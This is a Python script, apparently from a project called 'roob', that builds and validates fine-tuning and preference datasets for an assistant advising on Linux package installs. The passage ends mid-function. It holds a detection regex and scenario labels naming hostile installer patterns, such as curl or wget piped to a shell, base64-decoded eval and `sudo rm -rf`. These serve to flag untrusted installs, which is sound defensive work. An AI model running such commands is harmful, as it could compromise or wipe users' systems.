"""Build, validate, and Gemini-distill stratified SFT/DPO datasets for `roob`.

Reads `roob/data/seed_examples.jsonl`, verifies every assistant completion against the exact
`orbo` JSON schemas in `schemas.py`, optionally distills fresh examples across all 9 tasks
plus advisor-escalation calibration via `gemini-flash-lite-latest` (`--distill N`), synthesizes
hard negative JSON completions for DPO preference alignment, checkpoints progress to
`<out-dir>/distill_cache.jsonl`, and writes strictly validated:
  - `roob/data/processed/train.jsonl`
  - `roob/data/processed/val.jsonl`
  - `roob/data/processed/dpo_pairs.jsonl`
"""

from __future__ import annotations

import argparse
import hashlib
import json
import random
import re
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib
from collections import Counter
from concurrent.futures import FIRST_COMPLETED, Future, ThreadPoolExecutor, wait
from dataclasses import dataclass
from pathlib import Path
from typing import Any

SCRIPT_DIR = Path(__file__).resolve().parent
ROOB_DIR = SCRIPT_DIR.parent
if str(SCRIPT_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPT_DIR))

from roob_router import (
    GEMINI_ADVISOR_ENDPOINT,
    _ADVISOR_ALLOWED_HOSTS,
    _SafeAdvisorRedirectHandler,
    _load_gemini_api_key,
    _reject_control_chars,
    task_system_prompt,
)
from schemas import (
    ADVISOR_MODEL,
    ALLOWED_MANAGERS,
    ALLOWED_REPAIR_ACTIONS,
    CUSTOM_HOOK_EVENTS,
    CUSTOM_HOOK_ON_FAILURE,
    SUPPORTED_TASKS,
    TASK_SCHEMA_INSTRUCTIONS,
    has_insecure_scheme,
    has_placeholder_text,
    has_pseudo_scheme,
    is_advisor_escalation,
    is_pinned_versioned_url,
    is_safe_https_url,
    parse_json_object,
    validate_task_output,
)

DEFAULT_SEED_FILE = ROOB_DIR / "data" / "seed_examples.jsonl"
DEFAULT_OUT_DIR = ROOB_DIR / "data" / "processed"
CACHE_FILENAME = "distill_cache.jsonl"

_URL_IN_TEXT_RE = re.compile(r"https?://[^\s'\"`>)\]]+", re.IGNORECASE)
_UNSAFE_SHELL_RE = re.compile(
    r"(?:\brm\s+-rf\b|\b(?:curl|wget)\b.*\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b|\beval\s+|\bbase64\s+(?:-d|--decode)\b|\bchmod\s+(?:[ugoa]*\+s|[2467][0-7]{3})\b)",
    re.IGNORECASE,
)
_META_LEAK_RE = re.compile(
    r"(?:\bflawed\b|\bincorrect\b|\bbad\s+repair|\bbad\s+path\s+hook|\bbad\s+manager|\bbad\s+parameters?\b"
    r"|\battempting\s+bad\b|\bdo\s+incorrect\b|\bfailed\s+attempt\b|\bwrong\s+pick\b"
    r"|\binvalid\s+repair\b|\bunsafe\s+guess\b|\bintentionally\s+bad\b|\bsynthetic\s+negative\b|\bcorruptide\b)",
    re.IGNORECASE,
)
_REQUIRED_KEYS_BY_TASK: dict[str, tuple[str, ...]] = {
    "get_auto_select": ("selected_index", "confidence", "official", "reason", "warnings"),
    "warn_untrusted": ("trust_level", "score", "summary", "reasons"),
    "update_audit": ("summary", "system_suggestions", "entries", "repairs"),
    "list_trust_audit": ("summary", "system_suggestions", "entries", "repairs"),
    "debug": ("summary", "root_cause", "fix_steps", "orbo_commands"),
    "custom_hook_author": ("id", "name", "event", "kind", "on_failure"),
    "custom_hook_eval": ("ok", "level", "message", "details"),
    "ask": ("answer_summary", "recommendations"),
    "setup": ("overview", "groups"),
}

_RETRYABLE_HTTP_CODES = frozenset({429, 500, 502, 503, 504})


@dataclass(frozen=True, slots=True)
class SliceSpec:
    name: str
    task: str
    weight: float
    bucket: str  # "select_trust" | "audit" | "ask" | "ops_hooks" | "escalate"
    escalate: bool = False
    offline_standalone: bool = False
    submode: str = ""


# Exact README target mix (sums to 1.000):
#   get_auto_select + warn_untrusted : 35.0%
#   update_audit + list_trust_audit  : 20.0%
#   ask (positive + commercial)      : 20.0%
#   debug + custom_hook_* (+offline) : 13.0%
#   advisor escalation calibration   : 12.0%
SLICE_SPECS: tuple[SliceSpec, ...] = (
    SliceSpec("get_auto_select", "get_auto_select", 0.175, "select_trust"),
    SliceSpec("warn_untrusted", "warn_untrusted", 0.175, "select_trust"),
    SliceSpec("update_audit", "update_audit", 0.100, "audit"),
    SliceSpec("list_trust_audit", "list_trust_audit", 0.100, "audit"),
    SliceSpec("ask_positive", "ask", 0.140, "ask", submode="positive"),
    SliceSpec("ask_manual", "ask", 0.060, "ask", submode="manual"),
    SliceSpec("debug", "debug", 0.055, "ops_hooks"),
    SliceSpec("custom_hook_author", "custom_hook_author", 0.030, "ops_hooks"),
    SliceSpec("custom_hook_eval", "custom_hook_eval", 0.030, "ops_hooks"),
    SliceSpec("setup_offline", "setup", 0.015, "ops_hooks", offline_standalone=True, submode="offline"),
    SliceSpec("setup_escalate", "setup", 0.030, "escalate", escalate=True, submode="setup"),
    SliceSpec("get_auto_select_escalate", "get_auto_select", 0.025, "escalate", escalate=True, submode="ambiguous"),
    SliceSpec("warn_untrusted_escalate", "warn_untrusted", 0.025, "escalate", escalate=True, submode="ambiguous"),
    SliceSpec("ask_escalate", "ask", 0.025, "escalate", escalate=True, submode="ambiguous"),
    SliceSpec("audit_debug_escalate", "update_audit", 0.015, "escalate", escalate=True, submode="mixed"),
)
SLICE_BY_NAME: dict[str, SliceSpec] = {s.name: s for s in SLICE_SPECS}

_AUTO_SELECT_SCENARIOS: tuple[str, ...] = (
    "Verified official crates.io Rust CLI vs low-popularity npm binary wrapper typosquat",
    "Verified official Flathub desktop app vs outdated community Snap repack",
    "Official vendor HTTPS .deb release vs unverified mirror archive",
    "Official GitHub repo release vs similarly named fork with zero stars",
    "Official PyPI/uv tool vs @types/* TypeScript stub and abandoned 0.0.1 squat",
    "ALL candidates are bad (@types/* stub + typosquat + 0.0.1 stub): set selected_index=null, confidence='low', official=false",
    "Official Homebrew/Cargo/apt route vs outdated distro package lagging major versions",
    "Official Node/Go CLI on npm/GitHub vs typosquatted clone package with extra hyphen",
)

_WARN_TRUSTED_SCENARIOS: tuple[str, ...] = (
    "Official vendor HTTPS direct .deb with checksum and requires_sudo=true (must be trusted, score 5)",
    "Verified Flathub application with official reverse-DNS ID (must be trusted, score 4-5)",
    "Official crates.io or PyPI CLI release from verified upstream repo (must be trusted, score 4-5)",
    "Official GitHub HTTPS tarball release with SHA-256 checksum (must be trusted, score 4-5)",
)

_WARN_UNSAFE_SCENARIOS: tuple[str, ...] = (
    "Plain http:// shell install script with curl|bash (must be untrusted, score 1)",
    "Shell script using base64 -d piped to eval or bash (must be untrusted, score 1)",
    "Typosquatted npm/PyPI package imitating a famous Linux CLI tool (must be untrusted, score 1-2)",
    "Third-party repackaged binary fetched over plain http:// without checksum (must be untrusted, score 1-2)",
    "Suspicious script piping wget -qO- to sh with sudo rm -rf (must be untrusted, score 1)",
    "@types/* or stub package disguised as a desktop GUI app with non_app_warning (must be untrusted, score 1-2)",
)

_UPDATE_AUDIT_SCENARIOS: tuple[str, ...] = (
    "Pinned http:// AppImage with broken_updater=true on Ubuntu without libfuse2 alongside a healthy apt package",
    "Pinned GitHub /releases/download/vX.Y.Z URL needing update_source_url to floating https://github.com/owner/repo",
    "Pinned nodejs.org/dist/v20.x URL needing update_source_url to https://nodejs.org/dist/latest/",
    "Mix of healthy cargo/uv packages and one archive that linked 25 test scripts (reinstall_via_route)",
    "Flatpak app with missing flathub remote (repair_manager value='flathub') plus healthy apt tool",
    "Dangling symlink on tracked orbo package (repair_symlinks) plus missing PATH hook (repair_path_hook)",
    "Broken verify_status='FAIL' package with missing install_path needing remove_broken or reinstall_via_route",
)

_LIST_AUDIT_SCENARIOS: tuple[str, ...] = (
    "Healthy cargo/flatpak/apt packages alongside an untracked dangling symlink in ~/.local/bin (repair_symlinks)",
    "Untracked AppImage on Ubuntu 26.04 without libfuse2 needing method_rating<=2 and migration advice",
    "Global npm package flagged for low trust/outdated method next to verified official apt/cargo packages",
    "Backing manager binary missing from PATH (repair_manager or repair_path_hook) plus healthy local tools",
    "Multiple healthy official installs across apt, flatpak, uv, cargo confirming high trust_score=5 and flags=['ok']",
    "Unofficial third-party Snap repack flagged as better_alternative next to official Flathub app",
)

_ASK_POSITIVE_TOPICS: tuple[str, ...] = (
    "fast terminal file manager or disk usage analyzer for Ubuntu",
    "modern command-line JSON/YAML/TOML processor or HTTP client",
    "open-source Markdown note-taking or knowledge base desktop app",
    "lightweight Wayland-compatible screenshot, screen recorder, or clipboard tool",
    "Git TUI, diff viewer, or terminal multiplexer for Linux developers",
    "fast system monitor, network bandwidth monitor, or process viewer",
    "open-source password manager or SSH/TLS diagnostic utility",
    "container TUI, database GUI client, or API testing desktop tool",
    "audio editor, vector graphics app, or video transcoder for Ubuntu",
    "incremental encrypted backup or file synchronization tool for Linux",
    "modern Python/Rust CLI linting, formatting, or benchmarking utility",
    "PDF viewer, annotation tool, or OCR utility for Linux desktop",
    "log viewer, regex tester, or interactive shell history search tool",
    "SQLite/PostgreSQL desktop browser or terminal query tool",
    "terminal fuzzy finder, ripgrep alternative, or fast directory jumper",
    "open-source RSS reader, email client, or Matrix/IRC chat desktop app",
    "static site generator, LaTeX/Typst compiler, or technical docs builder",
    "open-source 3D modeling, CAD, or diagramming tool for Linux",
    "local video player, podcast manager, or music library desktop app",
    "wireguard/VPN client, firewall manager, or DNS debugging CLI",
    "benchmarking tool for CPU/disk/network or flamegraph profiler on Linux",
    "open-source hex editor, binary analyzer, or packet capture GUI",
    "command-line image optimizer, screenshot annotator, or color picker",
    "task runner, build system, or monorepo orchestration CLI",
    "local LLM runner, embedding CLI, or Python notebook workspace",
    "open-source spreadsheet, presentation, or office suite for Ubuntu",
    "archive manager, checksum verifier, or duplicate file finder",
    "hex/YAML diff tool, CSV/Parquet terminal explorer, or data wrangling CLI",
    "Kubernetes TUI, Terraform helper, or cloud secret scanner CLI",
    "accessibility screen reader, Pomodoro timer, or focus app for GNOME/KDE",
)

_ASK_MANUAL_TOPICS: tuple[str, ...] = (
    "CrowdStrike Falcon Sensor enterprise EDR agent on Ubuntu",
    "SentinelOne Linux agent requiring customer site token",
    "Burp Suite Professional authenticated license download on Linux",
    "IDA Pro commercial reverse-engineering suite on Ubuntu",
    "MATLAB licensed workstation installation on Ubuntu Linux",
    "Wolfram Mathematica commercial installer on Linux",
    "Splunk Enterprise authenticated portal package on Ubuntu",
    "DaVinci Resolve Studio paid license installer on Linux",
    "VMware Workstation Pro account-gated portal installer on Linux",
    "Microsoft Defender for Endpoint Linux enterprise onboarding",
    "Tenable Nessus Professional licensed scanner on Ubuntu",
    "Foundry Nuke commercial VFX tool requiring login portal",
    "Binary Ninja Commercial licensed desktop installer on Linux",
    "Rapid7 Insight Agent enterprise download requiring org token",
    "Palo Alto Networks Cortex XDR Linux agent onboarding portal",
    "Trend Micro Deep Security / Vision One Linux agent portal",
    "Bitdefender GravityZone Linux security agent console download",
    "Sophos Protection for Linux enterprise central installer",
    "Qualys Cloud Agent authenticated portal .deb for Ubuntu",
    "Tanium Client enterprise endpoint package requiring server config",
    "IBM SPSS Statistics licensed Linux workstation installer",
    "Stata MP commercial statistical software Linux installer",
    "SAS Studio / SAS Viya enterprise Linux license portal",
    "COMSOL Multiphysics commercial simulation suite on Ubuntu",
    "Ansys Fluent licensed HPC/workstation installer on Linux",
    "SideFX Houdini FX commercial installer requiring account login",
    "Autodesk Maya paid Linux workstation portal installer",
    "JetBrains CLion/Rider/PyCharm Professional enterprise offline license installer",
    "Oracle Database Enterprise Edition portal download for Linux",
    "Tableau Desktop/Server commercial enterprise download portal",
    "Okta Verify / enterprise ZTNA device agent portal for Linux",
    "Cisco Secure Client (AnyConnect) licensed VPN portal .deb",
    "Zscaler Client Connector enterprise Linux enrollment installer",
    "Netskope Client enterprise DLP agent portal installer",
    "GlobalProtect commercial VPN Linux tarball from customer portal",
    "Shutterstock / Adobe Creative Cloud web-only or proprietary non-Linux suite",
)

_DEBUG_SCENARIOS: tuple[str, ...] = (
    "AppImage fails with dlopen(): error loading libfuse.so.2 on Ubuntu 26.04 (has_libfuse2=false)",
    "Tool installed into ~/.local/bin succeeds but shell says command not found (bin_dir_on_path=false)",
    "Node.js runtime mismatch or EACCES permission denied during npm global install",
    "Dangling symlink in ~/.local/bin after manual move or interrupted update",
    "Flatpak install fails because flathub remote is not configured",
    "Downloaded .deb fails with wrong architecture (arm64 package on x86_64 host)",
    "Archive extraction failed due to SHA-256 checksum mismatch against expected digest",
    "Python CLI install blocked by PEP 668 externally-managed-environment error (suggest uv/pipx)",
    "Snap package blocked from reading dotfiles or ~/.ssh due to strict confinement",
    "Out-of-space error in /tmp or ~/.cache while unpacking large tarball",
    "TLS certificate verification failure behind corporate proxy",
    "Broken dpkg/apt dependencies after interrupted direct .deb install",
)

_HOOK_AUTHOR_SCENARIOS: tuple[tuple[str, str, str, str], ...] = (
    ("gemini_prompt", "pre_get", "warn", "Warn me before installing proprietary or GPL-incompatible software via orbo get"),
    ("gemini_prompt", "pre_install", "block", "Block plain http:// or unverified third-party mirrors before install"),
    ("gemini_prompt", "pre_get", "confirm", "Ask for confirmation when a candidate duplicates an already installed CLI tool"),
    ("gemini_prompt", "post_update", "warn", "Summarize newly updated packages and flag risky major version jumps after update"),
    ("gemini_prompt", "pre_install", "confirm", "Warn if an install requires sudo privileges and suggest user-scope alternatives"),
    ("gemini_prompt", "post_list", "warn", "Review package inventory and flag stale AppImages on hosts without libfuse2"),
    ("shell_command", "post_install", "warn", "Append timestamp, event, target, and manager to ~/.local/state/orbo-history.log after install"),
    ("shell_command", "post_update", "warn", "Send a desktop notification via notify-send when orbo update finishes"),
    ("shell_command", "pre_install", "block", "Check free disk space with df -Pm before installing and abort if low"),
    ("shell_command", "post_get", "warn", "Record installed package versions to a local CSV log after orbo get"),
    ("gemini_prompt", "pre_get", "block", "Block TypeScript @types/* stub packages or empty 0.0.1 placeholders"),
    ("gemini_prompt", "pre_get", "warn", "Flag any npm global package with low popularity or unverified maintainer"),
    ("gemini_prompt", "pre_install", "block", "Reject downloads lacking SHA-256 checksums or detached signatures"),
    ("gemini_prompt", "pre_install", "warn", "Warn when installing an AppImage on Ubuntu systems lacking libfuse2"),
    ("gemini_prompt", "pre_get", "confirm", "Prompt before installing snap packages with classic confinement"),
    ("gemini_prompt", "pre_update", "warn", "Highlight packages pinned to versioned GitHub release URLs before update"),
    ("gemini_prompt", "pre_update", "confirm", "Confirm before updating database servers or container runtimes"),
    ("gemini_prompt", "post_get", "warn", "Suggest shell completion setup tips after installing a CLI tool"),
    ("gemini_prompt", "post_install", "warn", "Flag newly installed GUI apps that lack desktop integration metadata"),
    ("gemini_prompt", "post_list", "warn", "Identify overlapping editors, terminals, or PDF viewers to reduce bloat"),
    ("gemini_prompt", "post_update", "warn", "List any failed integrity checks or broken updaters after orbo update"),
    ("gemini_prompt", "pre_get", "block", "Forbid installing packages from unofficial personal PPAs or random forks"),
    ("gemini_prompt", "pre_install", "confirm", "Require confirmation for shell script installers before running"),
    ("gemini_prompt", "pre_get", "warn", "Warn about AGPL-licensed server tools on corporate workstations"),
    ("gemini_prompt", "pre_install", "block", "Block archives hosted on file-sharing services or raw IP addresses"),
    ("gemini_prompt", "pre_get", "warn", "Check whether a Cargo crate requires a heavy C toolchain or OpenSSL dev headers"),
    ("gemini_prompt", "pre_get", "confirm", "Confirm before installing nightly, canary, alpha, or beta releases"),
    ("gemini_prompt", "pre_update", "warn", "Check for deprecated Python or Node runtimes before running updates"),
    ("gemini_prompt", "post_get", "warn", "Note whether the newly installed tool sends opt-out telemetry"),
    ("gemini_prompt", "post_install", "warn", "Remind me to verify permissions on newly installed ~/.local/bin scripts"),
    ("gemini_prompt", "pre_install", "warn", "Warn when installing x86_64 binaries on aarch64 ARM Linux machines"),
    ("gemini_prompt", "pre_get", "warn", "Flag packages whose last upstream release is more than two years old"),
    ("gemini_prompt", "post_list", "warn", "Highlight tools installed via curl scripts that should migrate to apt or flatpak"),
    ("gemini_prompt", "pre_install", "confirm", "Ask before adding third-party Flatpak remotes outside Flathub"),
    ("gemini_prompt", "pre_get", "block", "Block installing browser extensions or crypto wallets from unverified registries"),
    ("shell_command", "post_install", "warn", "Write a JSON audit line to ~/orbo-audit.jsonl on every install"),
    ("shell_command", "pre_update", "warn", "Check battery level or AC power status via /sys/class/power_supply before updates"),
    ("shell_command", "post_update", "warn", "Log update exit status and package name to syslog using logger"),
    ("shell_command", "post_get", "warn", "Play a gentle terminal bell or sound cue using printf '\\a' when orbo get finishes"),
    ("shell_command", "pre_install", "block", "Abort if free RAM in /proc/meminfo is under 1 GiB before large installs"),
    ("shell_command", "pre_get", "warn", "Verify network connectivity to github.com with curl -Is --max-time 3"),
    ("shell_command", "post_install", "warn", "Run hash -r reminder or echo PATH check into ~/.cache/orbo-last.txt"),
    ("shell_command", "post_list", "warn", "Snapshot package inventory timestamp to ~/.local/state/orbo-list.stamp"),
    ("shell_command", "pre_update", "block", "Stop update if a lockfile ~/.config/orbo/freeze exists"),
    ("shell_command", "post_get", "warn", "Back up ~/.local/bin symlink listing to ~/.local/state/orbo-bins.bak"),
)

_HOOK_EVAL_SCENARIOS: tuple[str, ...] = (
    "Block plain http:// direct download on pre_install (ok=false, level='block')",
    "Warn on proprietary commercial package on pre_get (ok=false, level='warn')",
    "Approve official verified Flathub/GitHub HTTPS package on pre_get (ok=true, level='info')",
    "Block install script using curl|bash on pre_install (ok=false, level='block')",
    "Warn on duplicate tool already installed via apt on pre_get (ok=false, level='warn')",
    "Approve routine healthy update summary on post_update (ok=true, level='info')",
    "Warn on AppImage install when has_libfuse2=false on pre_install (ok=false, level='warn')",
    "Approve clean package list check on post_list (ok=true, level='info')",
)

_SETUP_PROFILES: tuple[str, ...] = (
    "workspace",
    "ai tools",
    "statistics R/julia",
    "developer",
    "creative & media",
    "security & networking",
    "embedded Rust firmware development",
    "data engineering DuckDB/dbt/Python",
    "devops Kubernetes/Terraform CLI",
    "academic writing LaTeX/Typst/Zotero",
    "robotics ROS2 simulation workstation",
    "frontend web TypeScript/Playwright",
    "backend Go/PostgreSQL microservice dev",
    "bioinformatics Python/R/Nextflow",
    "geospatial GIS QGIS/GDAL",
    "audio production JACK/PipeWire DAW",
    "video editing and streaming workstation",
    "self-hosted homelab Docker/Podman server",
    "QA automation and load testing toolkit",
    "game development Godot/Blender indie setup",
)

_HARDWARE_PROFILES: tuple[dict[str, Any], ...] = (
    {"os": "Ubuntu 26.04 LTS", "arch": "x86_64", "gpu_vendor": "intel", "has_gui": True, "has_libfuse2": False, "session_type": "wayland", "ram_total_gb": 32},
    {"os": "Ubuntu 24.04 LTS", "arch": "x86_64", "gpu_vendor": "nvidia", "cuda_available": True, "has_gui": True, "has_libfuse2": False, "session_type": "x11", "ram_total_gb": 64},
    {"os": "Ubuntu 24.04 LTS", "arch": "x86_64", "gpu_vendor": "amd", "rocm_available": True, "has_gui": True, "has_libfuse2": True, "session_type": "wayland", "ram_total_gb": 32},
    {"os": "Debian 13", "arch": "x86_64", "gpu_vendor": "none", "has_gui": False, "has_libfuse2": False, "session_type": "headless", "ram_total_gb": 16},
    {"os": "Ubuntu 26.04 LTS", "arch": "aarch64", "gpu_vendor": "none", "has_gui": False, "has_libfuse2": False, "session_type": "headless", "ram_total_gb": 8},
)

_ESC_AUDIT_DEBUG_TASKS: tuple[str, ...] = (
    "update_audit",
    "list_trust_audit",
    "debug",
    "custom_hook_author",
    "custom_hook_eval",
)

_ESC_ASK_TOPICS: tuple[str, ...] = (
    "compare newest 2026 Wayland-native collaborative whiteboards with official Flatpak or .deb releases",
    "best newly launched 2026 local-first MCP desktop clients for Ubuntu with official AppImage or .deb",
    "latest 2026 Rust-based eBPF observability UIs with signed Ubuntu packages",
    "compare emerging 2026 open-source voice-to-text offline Linux apps with Intel Arc support",
    "obscure niche bioinformatics CLI launched in 2026 with prebuilt Linux binaries",
    "most secure 2026 quantum-resistant VPN Linux client with verified apt repo",
    "brand-new 2026 AI code review desktop apps supporting local Ollama on Ubuntu 26.04",
    "newest 2026 GPU-accelerated Linux terminal emulators with Wayland IME support",
    "compare emerging 2026 open-source local RAG document indexing desktop tools",
    "recently released 2026 RISC-V cross-compilation toolchain bundles for Ubuntu",
    "niche 2026 hardware synth/MIDI controller Linux companion apps with signed .deb",
    "latest 2026 passkey/FIDO2 desktop managers with official Flathub verification",
    "compare 2026 zero-knowledge encrypted calendar and mail Linux clients",
    "newest 2026 WebGPU CAD/3D viewport tools with native Linux releases",
    "emerging 2026 OpenTelemetry local desktop trace viewers for Linux developers",
    "recently announced 2026 open-source robotics telemetry visualizers for Ubuntu",
    "compare 2026 Wayland tiling compositor utilities with verified GitHub releases",
    "niche 2026 quantum chemistry / molecular dynamics GUIs with prebuilt Ubuntu packages",
)


def _norm_user_prompt(raw: str) -> str:
    text = raw.strip()
    try:
        obj = json.loads(text)
    except (json.JSONDecodeError, TypeError):
        return re.sub(r"\s+", " ", text.lower())
    return json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=False).lower()


def _prompt_key(task: str, user_text: str) -> str:
    return f"{task}::{_norm_user_prompt(user_text)}"


def _stable_split_hint(key: str, val_ratio: float = 0.125) -> str:
    digest = hashlib.sha256(key.encode("utf-8")).digest()
    bucket = int.from_bytes(digest[:4], "big") / float(2**32)
    return "val" if bucket < val_ratio else "train"


def load_jsonl(path: Path) -> list[dict[str, Any]]:
    records: list[dict[str, Any]] = []
    with path.open(encoding="utf-8") as fh:
        for line_no, raw in enumerate(fh, start=1):
            stripped = raw.strip()
            if not stripped:
                continue
            try:
                obj = json.loads(stripped)
            except json.JSONDecodeError as exc:
                raise ValueError(f"{path}:{line_no}: invalid JSON: {exc}") from exc
            if not isinstance(obj, dict):
                raise ValueError(f"{path}:{line_no}: expected JSON object.")
            records.append(obj)
    return records


def write_jsonl(path: Path, rows: list[dict[str, Any]]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_suffix(path.suffix + ".tmp")
    with tmp.open("w", encoding="utf-8") as fh:
        for row in rows:
            fh.write(json.dumps(row, ensure_ascii=False) + "\n")
    tmp.replace(path)


def validate_record(rec: dict[str, Any]) -> list[str]:
    """Validate one seed/distilled record against `orbo` schemas and DPO rules."""
    errs: list[str] = []
    task = str(rec.get("task") or "")
    if task not in SUPPORTED_TASKS:
        errs.append(f"Unknown task {task!r}")
        return errs
    msgs = rec.get("messages")
    if not isinstance(msgs, list) or len(msgs) < 3:
        errs.append("messages must be [system, user, assistant].")
        return errs
    roles = [m.get("role") for m in msgs if isinstance(m, dict)]
    if roles[-1] != "assistant":
        errs.append("Last message must have role='assistant'.")
        return errs
    if not str(msgs[1].get("content") or "").strip():
        errs.append("user message must be non-empty.")
        return errs
    assistant_content = str(msgs[-1].get("content") or "")
    parsed, parse_errs = parse_json_object(assistant_content)
    if parsed is None:
        errs.extend(parse_errs)
        return errs
    errs.extend(validate_task_output(task, parsed))

    rej = rec.get("rejected")
    if rej is not None:
        if not isinstance(rej, str) or not rej.strip():
            errs.append("rejected must be a non-empty string if present.")
        else:
            rej_obj, rej_parse = parse_json_object(rej)
            if rej_obj is None:
                errs.append(
                    f"rejected should be syntactically valid JSON so DPO learns semantic/safety preference: {rej_parse}"
                )
            elif json.dumps(rej_obj, sort_keys=True) == json.dumps(parsed, sort_keys=True):
                errs.append("rejected must differ from chosen assistant completion.")
    return errs


def _validate_distilled_semantics(
    spec: SliceSpec,
    task: str,
    user_val: Any,
    asst: dict[str, Any],
    sub_hint: str,
) -> list[str]:
    """Extra strict checks applied only to teacher-distilled rows."""
    errs = validate_task_output(task, asst)
    if errs:
        return errs

    escalated = is_advisor_escalation(asst)
    if spec.escalate:
        if not escalated:
            return [f"Slice {spec.name} requires escalate_to_advisor=true."]
        if asst.get("advisor_model") not in {None, ADVISOR_MODEL}:
            return [f"advisor_model must be {ADVISOR_MODEL!r}."]
        if asst.get("task") not in {None, task}:
            return [f"Escalation task {asst.get('task')!r} != {task!r}."]
        return []

    if escalated:
        return [f"Routine slice {spec.name} must not emit escalate_to_advisor=true."]

    if task == "ask":
        if not isinstance(user_val, str) or not user_val.strip():
            return ["ask user message must be a natural-language string."]
        recs = asst.get("recommendations") or []
        if not recs:
            return ["ask must contain at least 1 recommendation."]
        if spec.submode == "manual":
            if not any(r.get("installable") is False and not str(r.get("command") or "").strip() for r in recs):
                return ["ask_manual must contain at least one installable=false recommendation with empty command."]
        else:
            if not any(r.get("installable") is True for r in recs):
                return ["ask_positive must contain at least one installable=true recommendation."]
        for i, r in enumerate(recs):
            cmd = str(r.get("command") or "").strip()
            if r.get("installable") is True:
                if not cmd.startswith("orbo "):
                    return [f"recommendations[{i}].command must start with 'orbo '."]
                if has_insecure_scheme(cmd) or has_pseudo_scheme(cmd) or has_placeholder_text(cmd) or _UNSAFE_SHELL_RE.search(cmd):
                    return [f"recommendations[{i}].command fails safety checks: {cmd!r}"]
                if is_pinned_versioned_url(cmd):
                    return [f"recommendations[{i}].command uses pinned release URL: {cmd!r}"]
                for u in _URL_IN_TEXT_RE.findall(cmd):
                    if not is_safe_https_url(u):
                        return [f"recommendations[{i}].command embeds unsafe URL: {u!r}"]
            url = str(r.get("url") or "").strip()
            if url and (is_pinned_versioned_url(url) or has_placeholder_text(url)):
                return [f"recommendations[{i}].url uses pinned/placeholder URL: {url!r}"]

    elif task == "get_auto_select":
        if not isinstance(user_val, dict) or not isinstance(user_val.get("candidates"), list) or len(user_val["candidates"]) < 2:
            return ["get_auto_select user payload must be an object with >=2 candidates."]
        idx = asst.get("selected_index")
        if idx is not None and idx > len(user_val["candidates"]):
            return [f"selected_index={idx} out of bounds for {len(user_val['candidates'])} candidates."]
        if sub_hint == "all_bad" and idx is not None:
            return ["All-bad candidate scenario must set selected_index=null."]

    elif task == "warn_untrusted":
        if not isinstance(user_val, dict) or not user_val.get("target"):
            return ["warn_untrusted user payload must be an object with 'target'."]
        level = asst.get("trust_level")
        score = asst.get("score")
        if level == "trusted" and (not isinstance(score, int) or score < 4):
            return [f"Inconsistent warn_untrusted: trust_level='trusted' with score={score}."]
        if level == "caution" and score != 3:
            return [f"Inconsistent warn_untrusted: trust_level='caution' with score={score}."]
        if level == "untrusted" and (not isinstance(score, int) or score > 2):
            return [f"Inconsistent warn_untrusted: trust_level='untrusted' with score={score}."]
        if sub_hint == "unsafe" and (level != "untrusted" or not isinstance(score, int) or score > 2):
            return [f"Unsafe warn_untrusted scenario must be untrusted (score<=2), got {level}/{score}."]
        if sub_hint == "trusted" and (level != "trusted" or not isinstance(score, int) or score < 4):
            return [f"Trusted warn_untrusted scenario must be trusted (score>=4), got {level}/{score}."]
        alt = asst.get("safer_alternative")
        if isinstance(alt, str) and alt.strip():
            if "http://" in alt.lower() or "file://" in alt.lower() or _UNSAFE_SHELL_RE.search(alt):
                return [f"warn_untrusted safer_alternative is unsafe: {alt!r}"]

    elif task in {"update_audit", "list_trust_audit"}:
        if not isinstance(user_val, dict) or not isinstance(user_val.get("audited_packages"), list) or not user_val["audited_packages"]:
            return [f"{task} user payload must include non-empty 'audited_packages'."]
        if not asst.get("entries"):
            return [f"{task} must include non-empty 'entries'."]
        for i, rep in enumerate(asst.get("repairs") or []):
            act = rep.get("action")
            val = str(rep.get("value") or "")
            if act in {"update_source_url", "remove_broken"} and not str(rep.get("orbo_id") or "").strip():
                return [f"repairs[{i}] action={act!r} requires non-empty orbo_id."]
            if act == "update_source_url":
                if is_pinned_versioned_url(val) or has_placeholder_text(val):
                    return [f"repairs[{i}] update_source_url must be floating non-placeholder, not: {val!r}"]
            if act == "reinstall_via_route" and re.match(r"^[a-zA-Z][a-zA-Z0-9+.-]*://", val):
                if not is_safe_https_url(val) or is_pinned_versioned_url(val) or has_placeholder_text(val):
                    return [f"repairs[{i}] reinstall_via_route URL must be safe floating https://, got {val!r}"]

    elif task == "debug":
        if not isinstance(user_val, dict) or not user_val.get("user_problem"):
            return ["debug user payload must include 'user_problem'."]
        if not asst.get("fix_steps"):
            return ["debug must include non-empty fix_steps."]
        for cmd in [*(asst.get("orbo_commands") or []), *(asst.get("fix_steps") or [])]:
            if _UNSAFE_SHELL_RE.search(str(cmd)):
                return [f"Unsafe shell pattern in debug output: {cmd!r}"]

    elif task == "custom_hook_author":
        if not isinstance(user_val, dict) or not user_val.get("user_request"):
            return ["custom_hook_author user payload must include 'user_request'."]
        if asst.get("kind") == "shell_command":
            cmd = str(asst.get("command") or "")
            if _UNSAFE_SHELL_RE.search(cmd):
                return [f"Unsafe shell pattern in custom_hook_author command: {cmd!r}"]

    elif task == "custom_hook_eval":
        if not isinstance(user_val, dict) or not user_val.get("hook_prompt") or not isinstance(user_val.get("context"), dict):
            return ["custom_hook_eval user payload must include 'hook_prompt' and 'context' object."]

    elif task == "setup":
        if not isinstance(user_val, dict):
            return ["setup user payload must be an object."]
        if spec.offline_standalone and user_val.get("offline_standalone") is not True:
            return ["setup_offline user payload must set offline_standalone=true."]
        for g in asst.get("groups") or []:
            if not str(g.get("description") or "").strip():
                return ["setup group missing non-empty description."]
            for s in g.get("suggestions") or []:
                for req_k in ("package_query", "summary", "why_for_system", "preferred_route"):
                    if not str(s.get(req_k) or "").strip():
                        return [f"setup suggestion missing non-empty {req_k!r}."]
                durl = s.get("direct_url")
                if durl is not None and (is_pinned_versioned_url(str(durl)) or has_placeholder_text(str(durl))):
                    return [f"setup direct_url must be floating non-placeholder, got {durl!r}"]

    return []


def _slugify(text: str) -> str:
    slug = re.sub(r"[^a-z0-9]+", "-", text.lower()).strip("-")
    return slug or "tool"


def _classify_dpo_category(task: str, chosen: dict[str, Any], rejected: dict[str, Any]) -> str:
    if is_advisor_escalation(chosen) and not is_advisor_escalation(rejected):
        return "guess_instead_of_escalate"
